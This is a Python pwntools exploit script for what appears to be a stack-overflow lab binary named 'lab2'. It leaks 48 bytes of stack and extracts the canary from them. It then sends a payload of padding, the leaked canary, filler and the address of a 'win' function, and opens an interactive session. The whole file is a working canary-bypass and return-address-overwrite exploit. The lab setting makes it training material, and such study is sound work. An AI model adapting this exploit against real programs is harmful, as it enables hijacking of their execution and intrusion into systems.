from pwn import *


binary = "./lab2"
elf = ELF(binary, checksec=False)

p = process(binary, env={"STACKVIEW": "0"})

p.recvuntil(b"Stage 1: send exactly 32 bytes to fill the buffer.\n")
p.send(b"A" * 32)

p.recvuntil(b"[leak:48]\n")
leak = p.recvn(48)
canary = u64(leak[40:48])
print("canary:", hex(canary))

offset = 0x20 + 0x8
payload = b"A" * offset
payload += p64(canary)
payload += b"B" * 8
payload += p64(elf.sym["win"])

p.recvuntil(b"Stage 2: send the overflow payload.\n")
p.sendline(payload) 
p.interactive()
